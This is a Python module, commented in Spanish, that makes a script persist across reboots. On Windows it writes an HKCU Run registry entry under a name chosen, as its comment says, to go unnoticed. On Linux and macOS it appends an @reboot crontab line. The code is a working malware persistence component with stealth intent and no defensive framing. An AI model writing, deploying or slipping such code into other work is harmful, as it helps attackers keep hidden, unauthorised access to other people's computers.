import os
import sys
import platform


def agregar_persistencia():
    """
    Añade persistencia al inicio de sesión según el sistema operativo.
    - Windows: entrada en el registro (HKCU Run)
    - Linux/macOS: entrada en crontab con @reboot
    """
    sistema = platform.system()
    if sistema == 'Windows':
        _persistencia_windows()
    elif sistema in ('Linux', 'Darwin'):
        _persistencia_unix()
    else:
        print(f"[!] Persistencia no implementada para {sistema}")


def _persistencia_windows():
    try:
        import winreg
        clave = winreg.HKEY_CURRENT_USER
        # HKCU\Run se ejecuta al iniciar sesión sin necesitar privilegios de administrador
        subclave = r"Software\Microsoft\Windows\CurrentVersion\Run"
        with winreg.OpenKey(clave, subclave, 0, winreg.KEY_SET_VALUE) as key:
            # Nombre genérico para pasar desapercibido en el registro
            winreg.SetValueEx(
                key, "ActualizacionSistema", 0, winreg.REG_SZ,
                # sys.executable garantiza usar el intérprete Python correcto del entorno activo
                f'{sys.executable} "{os.path.abspath(__file__)}"'
            )
        print("[+] Persistencia añadida (Windows registro)")
    except Exception as e:
        print(f"[!] Error en persistencia Windows: {e}")


def _persistencia_unix():
    try:
        # @reboot ejecuta el comando una vez al arrancar el sistema, sin necesitar root
        entrada = f"@reboot {sys.executable} {os.path.abspath(__file__)}\n"
        # 2>/dev/null suprime el error de crontab vacío en sistemas sin entradas previas
        crontab_actual = os.popen("crontab -l 2>/dev/null").read()
        # Comprobar si ya existe la entrada para no duplicarla en el crontab
        if entrada.strip() not in crontab_actual:
            nuevo_crontab = crontab_actual + entrada
            # Escribir el crontab completo de nuevo: es la única forma portable de editarlo
            os.system(f'(echo "{nuevo_crontab.strip()}") | crontab -')
            print("[+] Persistencia añadida (crontab @reboot)")
        else:
            print("[*] Persistencia ya existente en crontab")
    except Exception as e:
        print(f"[!] Error en persistencia Unix: {e}")
